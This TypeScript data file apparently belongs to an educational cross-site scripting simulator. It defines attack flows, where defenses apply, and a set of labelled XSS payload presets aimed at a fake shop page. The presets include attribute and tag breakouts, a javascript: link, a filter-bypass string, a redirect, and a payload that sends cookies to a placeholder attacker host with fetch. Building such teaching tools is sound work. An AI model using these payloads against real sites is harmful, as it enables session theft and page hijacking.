import type { IPreset, TFlow, TStep } from "./types";

/** 가짜 페이지의 주소. 실제로 열리지 않는 예약 도메인이다. */
export const VICTIM_ORIGIN = "https://shop.example";
/** 예시가 값을 보내려는 곳. 예약 도메인이라 어디에도 닿지 않는다. */
const ATTACKER_ORIGIN = "https://attacker.example";

/** 가짜 페이지가 가진 비밀값. 실제 값은 쓰지 않는다. */
export const FAKE_SECRETS = {
  cookie: "session=FAKE-SESSION-0000; role=demo",
  storage: { token: "FAKE-TOKEN-0000", user: "demo-user" },
} as const;

export const FLOW_STEPS: Record<TFlow, TStep[]> = {
  stored: ["input", "db", "server", "browser"],
  reflected: ["query", "server", "browser"],
  dom: ["hash", "script", "dom"],
  message: ["sender", "script", "dom"],
};

/** 방어가 적용되는 단계 */
export const DEFENSE_STEP: Record<TFlow, TStep> = {
  stored: "server",
  reflected: "server",
  dom: "script",
  message: "script",
};

export const PRESETS: IPreset[] = [
  {
    id: "script-tag",
    label: {
      ko: "script 태그",
      en: "Script tag",
      ja: "script タグ",
      zh: "script 标签",
    },
    payload: '<script>alert("XSS: " + document.cookie)</script>',
    flow: "stored",
    context: "html",
    defense: "none",
  },
  {
    id: "img-onerror",
    label: {
      ko: "이미지 onerror",
      en: "Image onerror",
      ja: "画像の onerror",
      zh: "图片 onerror",
    },
    payload: `<img src="x" onerror="document.querySelector('h1').textContent = 'HACKED'">`,
    flow: "stored",
    context: "html",
    defense: "none",
  },
  {
    id: "svg-onload",
    label: {
      ko: "SVG onload",
      en: "SVG onload",
      ja: "SVG の onload",
      zh: "SVG 的 onload",
    },
    payload: `<svg onload="alert(localStorage.getItem('token'))"></svg>`,
    flow: "reflected",
    context: "html",
    defense: "none",
  },
  {
    id: "attr-breakout",
    label: {
      ko: "속성 탈출",
      en: "Attribute breakout",
      ja: "属性からの脱出",
      zh: "属性逃逸",
    },
    payload: `"><img src="x" onerror="alert('XSS')">`,
    flow: "reflected",
    context: "attr",
    defense: "none",
  },
  {
    id: "textarea-breakout",
    label: {
      ko: "textarea 탈출",
      en: "Textarea breakout",
      ja: "textarea からの脱出",
      zh: "textarea 逃逸",
    },
    payload: `</textarea><img src="x" onerror="alert('XSS')">`,
    flow: "stored",
    context: "textarea",
    defense: "none",
  },
  {
    id: "script-string",
    label: {
      ko: "script 문자열 탈출",
      en: "Script string breakout",
      ja: "script 文字列からの脱出",
      zh: "script 字符串逃逸",
    },
    payload: '"; alert("XSS: " + document.cookie); //',
    flow: "reflected",
    context: "script",
    defense: "none",
  },
  {
    id: "javascript-url",
    label: {
      ko: "javascript: 링크",
      en: "javascript: link",
      ja: "javascript: リンク",
      zh: "javascript: 链接",
    },
    payload: "javascript:alert(document.cookie)",
    flow: "stored",
    context: "href",
    defense: "none",
  },
  {
    id: "dom-innerhtml",
    label: {
      ko: "innerHTML 삽입",
      en: "innerHTML sink",
      ja: "innerHTML への挿入",
      zh: "innerHTML 注入",
    },
    payload: '<img src="x" onerror="alert(document.cookie)">',
    flow: "dom",
    context: "html",
    defense: "none",
  },
  {
    id: "post-message",
    label: {
      ko: "postMessage 수신",
      en: "postMessage listener",
      ja: "postMessage の受信",
      zh: "postMessage 监听",
    },
    payload: `<img src="x" onerror="alert('postMessage XSS')">`,
    flow: "message",
    context: "html",
    defense: "none",
  },
  {
    id: "cookie-exfil",
    label: {
      ko: "쿠키 탈취 시도",
      en: "Cookie exfiltration",
      ja: "Cookie の窃取",
      zh: "窃取 Cookie",
    },
    payload: `<script>fetch("${ATTACKER_ORIGIN}/steal?c=" + encodeURIComponent(document.cookie))</script>`,
    flow: "stored",
    context: "html",
    defense: "none",
  },
  {
    id: "redirect",
    label: {
      ko: "리다이렉트",
      en: "Redirect",
      ja: "リダイレクト",
      zh: "页面跳转",
    },
    payload: `<script>location.href = "${ATTACKER_ORIGIN}/login"</script>`,
    flow: "reflected",
    context: "html",
    defense: "none",
  },
  {
    id: "filter-bypass",
    label: {
      ko: "필터 우회",
      en: "Filter bypass",
      ja: "フィルターのバイパス",
      zh: "绕过过滤",
    },
    payload: '<scr<script>ipt>alert("XSS")</scr</script>ipt>',
    flow: "stored",
    context: "html",
    defense: "stripScript",
  },
];
